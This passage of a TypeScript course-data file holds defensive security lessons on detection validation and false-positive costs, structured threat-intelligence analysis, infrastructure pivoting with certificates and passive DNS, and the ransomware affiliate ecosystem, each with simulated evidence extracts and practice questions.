    "content": "source=process_creation volume=1.2M/day commandline_field=missing\nsource=dns volume drop 98% at 02:00 retention=30d dwell_estimate=60d",
    "proves": "Field gap, source outage and retention shortfall.",
    "doesNotProve": "Attacker presence."
   }
  ],
  "interview": [
   "Field-level coverage?",
   "Ingestion drop meaning?",
   "Retention maths?"
  ],
  "refs": [
   {
    "label": "MITRE data sources",
    "note": "Coverage mapping"
   },
   {
    "label": "OCSF",
    "note": "Normalisation"
   }
  ],
  "summary": {
   "keyPoints": [
    "Coverage mapping",
    "Data quality",
    "Cost tiers",
    "Retention vs dwell"
   ],
   "next": "Next, efficacy and FP economics."
  }
 },
 {
  "id": "ddet-03",
  "title": "Efficacy: Purple-Team Validation, False-Positive Economics and Tuning",
  "mins": 30,
  "sections": [
   {
    "h": "Atomic validation",
    "md": "Purple-team atomics (Atomic Red Team style) execute one technique safely and check telemetry, detection and alert routing end to end. A rule that fires in the SIEM but never reaches the queue has failed validation."
   },
   {
    "h": "Efficacy metrics",
    "md": "Measure detection rate per technique, time-to-detect, alert precision and analyst handling time. Coverage maps without efficacy numbers are marketing. Track regression: last quarter's detected technique must still detect after parser changes."
   },
   {
    "h": "FP economics",
    "md": "Every false positive costs analyst minutes and trust. Price rules: volume x handling time vs risk reduced. A rule costing 10 analyst-hours a week for low-severity noise gets tuned, demoted to hunt, or deleted — explicitly."
   },
   {
    "h": "Tuning discipline",
    "md": "Tune with narrow, signed, expiring exclusions; broad allowlists are attacker camouflage. Every exclusion carries owner, reason, expiry and the test fixture proving the attack still fires around it."
   },
   {
    "h": "Feedback loop",
    "md": "Analyst verdicts (TP/FP/BTP) feed tuning backlog weekly. Detection engineering without analyst feedback optimises for the lab, not the queue. Close the loop visibly so analysts keep labelling honestly."
   }
  ],
  "tips": [
   "Validate end to end",
   "Efficacy numbers, not maps",
   "Price false positives",
   "Exclusions expire"
  ],
  "objectives": [
   "Run atomic purple-team validation",
   "Measure efficacy and regression",
   "Price FP cost per rule",
   "Tune with expiring narrow exclusions",
   "Close analyst feedback loops"
  ],
  "worked": {
   "scenario": "Encoded-PowerShell rule validated. Synthetic training data.",
   "steps": [
    {
     "action": "Atomic",
     "detail": "Technique executed, alert reached queue in 4 min."
    },
    {
     "action": "Economics",
     "detail": "FP 3/week x 12 min — acceptable for severity."
    },
    {
     "action": "Tuning",
     "detail": "Build-server exclusion signed, 90-day expiry."
    }
   ],
   "verdict": "Efficacy proven end to end with priced FPs."
  },
  "mistakes": [
   "SIEM-only validation",
   "Broad permanent allowlists",
   "Ignoring analyst verdicts"
  ],
  "practice": {
   "guided": "Design an atomic test for one rule, writing down each pivot and the evidence that justified it.",
   "challenge": "Price its FPs. Defend the verdict with evidence, then defend the conclusion against the strongest alternative explanation."
  },
  "takeaway": "Efficacy is measured in the queue, priced in analyst minutes.",
  "intro": "Purple-team validation and FP economics separate detection programmes from rule collections.",
  "prereqs": [],
  "baseline": [
   {
    "context": "Validation",
    "normal": "Telemetry to queue end to end",
    "suspicious": "Rule fires in SIEM",
    "note": "Routing included"
   },
   {
    "context": "Tuning",
    "normal": "Narrow, expiring exclusions",
    "suspicious": "Permanent allowlists",
    "note": "Camouflage risk"
   },
   {
    "context": "Evidence standard",
    "normal": "Corroborated across independent sources",
    "suspicious": "Single-source claim treated as proof",
    "note": "Regression tracked quarterly."
   }
  ],
  "evidence": [
   {
    "label": "Efficacy extract",
    "source": "Case extract (SIMULATED training data) — synthetic training data",
    "kind": "other",
    "content": "atomic=T1059.001 encoded powershell detected=4min queue=yes\nrule volume=11/week tp=8 fp=3 handling=12min exclusion=build-server expiry=90d",
    "proves": "End-to-end detection with priced false positives.",
    "doesNotProve": "Coverage of other techniques."
   }
  ],
  "interview": [
   "Atomic validation scope?",
   "FP pricing formula?",
   "Exclusion discipline?"
  ],
  "refs": [
   {
    "label": "Atomic Red Team",
    "note": "Technique tests"
   },
   {
    "label": "Detection efficacy practice",
    "note": "Metrics"
   }
  ],
  "summary": {
   "keyPoints": [
    "Atomic validation",
    "Efficacy metrics",
    "FP economics",
    "Feedback loop"
   ],
   "next": "Detection depth complete: code, telemetry, efficacy."
  }
 }
]

export const DEPTH2_CTI401_LESSONS: TrackLesson[] = [
 {
  "id": "dcti-03",
  "title": "Structured Analysis: ACH, Key Assumptions and Bias Control",
  "mins": 30,
  "sections": [
   {
    "h": "Analysis of competing hypotheses",
    "md": "ACH lists hypotheses, evidence for/against each, and seeks disconfirming evidence. The best hypothesis is the one with least inconsistent evidence, not most supporting. Attribution, criminal affiliate and false-flag hypotheses compete explicitly."
   },
   {
    "h": "Key assumptions check",
    "md": "Every assessment rests on assumptions: telemetry completeness, source reliability, actor capability. List them, rate confidence, and state what would change the conclusion. Hidden assumptions are how confident wrong assessments happen."
   },
   {
    "h": "Bias control",
    "md": "Anchoring on first indicator, availability of recent campaigns, and mirror-imaging actor logic distort analysis. Red-team the assessment: argue the strongest alternative, seek base rates, and separate observation from inference in writing."
   },
   {
    "h": "Confidence language",
    "md": "Use calibrated language: likely/unlikely with defined ranges, confidence separate from probability. 'High confidence, unlikely' is coherent; vague 'possibly maybe' helps no decision-maker. State evidence quality behind confidence."
   },
   {
    "h": "Decision relevance",
    "md": "Analysis answers a decision: block, hunt, patch, warn, invest. Structure products around the decision, deadline and audience. Intelligence that changes no decision is trivia with classification markings."
   }
  ],
  "tips": [
   "Disconfirm, do not just confirm",
   "Assumptions listed and rated",
   "Confidence separate from probability",
   "Analysis serves a decision"
  ],
  "objectives": [
   "Run ACH on competing hypotheses",
   "Perform key-assumptions checks",
   "Control cognitive bias in assessments",
   "Use calibrated confidence language",
   "Structure products around decisions"
  ],
  "worked": {
   "scenario": "Cluster may be affiliate or state actor. Synthetic training data.",
   "steps": [
    {
     "action": "ACH",
     "detail": "Three hypotheses scored against evidence; affiliate least inconsistent."
    },
    {
     "action": "Assumptions",
     "detail": "Telemetry completeness rated medium; gaps stated."
    },
    {
     "action": "Product",
     "detail": "Decision brief: hunt + warn, confidence calibrated."
    }
   ],
   "verdict": "Assessment survives red-teaming with assumptions visible."
  },
  "mistakes": [
   "Confirming only the favourite hypothesis",
   "Hidden assumptions",
   "Vague confidence language"
  ],
  "practice": {
   "guided": "Build an ACH matrix for the cluster, writing down each pivot and the evidence that justified it.",
   "challenge": "State assumptions. Defend the verdict with evidence, then defend the conclusion against the strongest alternative explanation."
  },
  "takeaway": "Structured analysis makes being wrong harder and changing your mind cheaper.",
  "intro": "ACH, assumptions and bias control turn indicator piles into defensible assessments.",
  "prereqs": [],
  "baseline": [
   {
    "context": "Hypotheses",
    "normal": "Competing, disconfirmation sought",
    "suspicious": "One favourite",
    "note": "Least inconsistent wins"
   },
   {
    "context": "Confidence",
    "normal": "Calibrated, separate from probability",
    "suspicious": "Vague hedging",
    "note": "Defined language"
   },
   {
    "context": "Evidence standard",
    "normal": "Corroborated across independent sources",
    "suspicious": "Single-source claim treated as proof",
    "note": "Observation vs inference separated."
   }
  ],
  "evidence": [
   {
    "label": "ACH extract",
    "source": "Case extract (SIMULATED training data) — synthetic training data",
    "kind": "other",
    "content": "hypotheses=affiliate,state,false-flag evidence rows=14\nleast inconsistent=affiliate key assumption=telemetry completeness (medium)\ndecision=hunt+warn deadline=24h",
    "proves": "Competing hypotheses scored with assumptions stated.",
    "doesNotProve": "True attribution."
   }
  ],
  "interview": [
   "ACH winning rule?",
   "Key assumptions check?",
   "Confidence vs probability?"
  ],
  "refs": [
   {
    "label": "Structured analytic techniques",
    "note": "ACH and bias"
   },
   {
    "label": "Intelligence analysis tradecraft",
    "note": "Calibration"
   }
  ],
  "summary": {
   "keyPoints": [
    "ACH",
    "Assumptions",
    "Bias control",
    "Decision relevance"
   ],
   "next": "Next, infrastructure pivoting and clustering."
  }
 },
 {
  "id": "dcti-04",
  "title": "Infrastructure Pivoting: Certificates, DNS History and Clustering",
  "mins": 30,
  "sections": [
   {
    "h": "Pivot graph",
    "md": "Domains, IPs, certificates, registrant artefacts, analytics IDs and hosting patterns form a pivot graph. Strong pivots (unique certificate, rare registrant email) cluster tightly; weak pivots (shared hosting IP, public resolver) cluster innocents. Weight pivots by rarity."
   },
   {
    "h": "Certificate transparency",
    "md": "CT logs reveal subdomains and related certificates before use. Same SAN patterns, issuer timing and key reuse link infrastructure. Pre-registered lookalike domains in CT are early warning for phishing campaigns."
   },
   {
    "h": "Passive DNS history",
    "md": "Historical resolutions show infrastructure reuse across campaigns and fast-flux patterns. Current resolution alone misses rotated infrastructure; history with first/last seen and TTL behaviour tells the story."
   },
   {
    "h": "Clustering discipline",
    "md": "Clusters are hypotheses with confidence, not actor attribution. Shared tooling, bulletproof hosting and resold infrastructure blur boundaries. Label clusters by behaviour/infrastructure, merge/split as evidence changes, keep provenance per link."
   },
   {
    "h": "Operationalising pivots",
    "md": "New cluster infrastructure becomes hunt/block candidates with expiry and confidence. Feed back sightings: confirmed malicious use raises cluster confidence; benign explanation splits the cluster. Pivoting without feedback is graph art."
   }
  ],
  "tips": [
   "Weight pivots by rarity",
   "CT logs are early warning",
   "History beats current resolution",
   "Clusters are hypotheses"
  ],
  "objectives": [
   "Build weighted infrastructure pivot graphs",
   "Use certificate transparency for discovery",
   "Read passive DNS history",
   "Cluster with confidence and provenance",
   "Operationalise pivots with feedback"
  ],
  "worked": {
   "scenario": "Phishing domain pivots to 14 lookalikes. Synthetic training data.",
   "steps": [
    {
     "action": "Pivot",
     "detail": "Shared cert SAN pattern + registrant artefact."
    },
    {
     "action": "History",
     "detail": "Passive DNS shows rotation across 3 IPs."
    },
    {
     "action": "Feed",
     "detail": "Domains blocked with expiry; sightings requested."
    }
   ],
   "verdict": "Cluster operationalised with confidence and feedback."
  },
  "mistakes": [
   "Clustering on shared hosting IPs",
   "Attributing clusters to actors",
   "Pivoting without feedback"
  ],
  "practice": {
   "guided": "Weight the pivots in the extract, writing down each pivot and the evidence that justified it.",
   "challenge": "Decide block vs hunt. Defend the verdict with evidence, then defend the conclusion against the strongest alternative explanation."
  },
  "takeaway": "Infrastructure pivoting is rarity-weighted graph reasoning with feedback.",
  "intro": "Certificates, passive DNS and clustering turn one domain into a campaign picture.",
  "prereqs": [],
  "baseline": [
   {
    "context": "Pivots",
    "normal": "Rarity-weighted",
    "suspicious": "Shared IP = same actor",
    "note": "Weak pivots mislead"
   },
   {
    "context": "Clusters",
    "normal": "Hypotheses with confidence",
    "suspicious": "Attribution",
    "note": "Provenance per link"
   },
   {
    "context": "Evidence standard",
    "normal": "Corroborated across independent sources",
    "suspicious": "Single-source claim treated as proof",
    "note": "Sightings update confidence."
   }
  ],
  "evidence": [
   {
    "label": "Pivot extract",
    "source": "Case extract (SIMULATED training data) — synthetic training data",
    "kind": "other",
    "content": "domain=payroll-verify.example cert SAN pattern=payroll-*.example issuer timing=burst\npassive dns 3 IPs in 7d ttl=60 registrant artefact=rare\nshared hosting ip also hosts 400 benign domains",
    "proves": "Strong cert/registrant pivots, weak shared-IP pivot.",
    "doesNotProve": "Actor identity."
   }
  ],
  "interview": [
   "Strong vs weak pivots?",
   "CT log value?",
   "Cluster vs attribution?"
  ],
  "refs": [
   {
    "label": "Certificate transparency",
    "note": "CT logs"
   },
   {
    "label": "Passive DNS practice",
    "note": "History analysis"
   }
  ],
  "summary": {
   "keyPoints": [
    "Pivot graph",
    "CT early warning",
    "Passive DNS",
    "Clustering discipline"
   ],
   "next": "Next, ransomware ecosystem intelligence."
  }
 },
 {
  "id": "dcti-05",
  "title": "Ransomware Ecosystem: Affiliates, Leak Sites and Negotiation Intel Ethics",
  "mins": 30,
  "sections": [
   {
    "h": "Ransomware-as-a-service",
    "md": "Core groups provide encryptor, leak site and negotiation; affiliates breach and deploy. Same encryptor does not mean same affiliate, and affiliate rebranding breaks name-based tracking. Track TTPs, infrastructure and negotiation artefacts, not just brand."
   },
   {
    "h": "Leak-site intelligence",
    "md": "Leak sites signal exfiltration claims, victim naming and countdown pressure. Claims are marketing until data samples verify. Monitor for your sector, verify samples lawfully, and warn potential victims through proper channels."
   },
   {
    "h": "Initial access markets",
    "md": "Access brokers sell footholds (VPN, RDP, webshell) to affiliates. Broker listings precede ransomware by days/weeks — sector-level warning value. Handling stolen-data markets requires legal/ethical boundaries: observe, do not purchase victim data."
   },
   {
    "h": "Negotiation intel ethics",
    "md": "Negotiation transcripts reveal actor professionalism, decryption reliability and data-deletion honesty — from lawful sources (insurer/law-enforcement reporting, published research). Analysts do not negotiate, pay, or access victim data without authority."
   },
   {
    "h": "Defensive translation",
    "md": "Ecosystem intel becomes controls: patch edge devices brokers exploit, hunt affiliate TTPs, test backups against double extortion, prepare leak-response comms. Intel that does not change controls is true-crime reading."
   }
  ],
  "tips": [
   "Brand is not affiliate",
   "Leak claims need verification",
   "Brokers precede ransomware",
   "Observe lawfully, never purchase victim data"
  ],
  "objectives": [
   "Explain RaaS affiliate structure",
   "Assess leak-site claims critically",
   "Use access-broker signals for warning",
   "Apply legal/ethical boundaries",
   "Translate ecosystem intel into controls"
  ],
  "worked": {
   "scenario": "Leak site names a sector peer. Synthetic training data.",
   "steps": [
    {
     "action": "Verify",
     "detail": "Sample checked via lawful channel; claim credible."
    },
    {
     "action": "Warn",
     "detail": "Sector peers warned through ISAC, TLP respected."
    },
    {
     "action": "Controls",
     "detail": "Edge patching + backup tests prioritised."
    }
   ],
   "verdict": "Ecosystem intel converted to sector defence."
  },
  "mistakes": [
   "Equating encryptor brand with affiliate",
   "Treating leak claims as proof",
   "Purchasing victim data"
  ],
  "practice": {
   "guided": "Assess the leak claim in the extract, writing down each pivot and the evidence that justified it.",
   "challenge": "Translate to controls. Defend the verdict with evidence, then defend the conclusion against the strongest alternative explanation."
  },
  "takeaway": "Ecosystem intelligence earns its keep by changing controls before encryption.",
  "intro": "Affiliates, brokers and leak sites form an economy; defenders read it to act earlier.",
  "prereqs": [],
  "baseline": [
   {
    "context": "Attribution",
    "normal": "TTP/infrastructure based",
    "suspicious": "Brand based",
    "note": "Affiliates rebrand"
   },
   {
    "context": "Ethics",
    "normal": "Lawful observation only",
    "suspicious": "Buying victim data",
    "note": "Boundaries explicit"
   },
   {
    "context": "Evidence standard",
    "normal": "Corroborated across independent sources",
    "suspicious": "Single-source claim treated as proof",
    "note": "Leak claims verified."
   }
  ],
  "evidence": [
   {
    "label": "Ecosystem extract",
    "source": "Case extract (SIMULATED training data) — synthetic training data",
    "kind": "other",
    "content": "leak site claim victim=sector-peer countdown=72h sample=unverified\naccess broker listing vpn foothold sector=finance price=listed\nencryptor brand=X affiliate TTPs match prior cluster",
    "proves": "Claim plus broker signal requiring verification and warning.",
    "doesNotProve": "That data was truly exfiltrated."
   }
  ],
  "interview": [
   "RaaS structure?",
   "Leak claim verification?",
   "Ethical boundaries?"
  ],
  "refs": [
   {
    "label": "Ransomware ecosystem research",
    "note": "Affiliates and brokers"
   },
   {
    "label": "CISA guidance",
    "note": "Double extortion"
   }
  ],
  "summary": {
   "keyPoints": [
    "RaaS structure",
    "Leak-site intel",
    "Broker signals",
    "Defensive translation"
   ],
   "next": "CTI depth complete: analysis, pivoting, ecosystem."
  }
 }
]

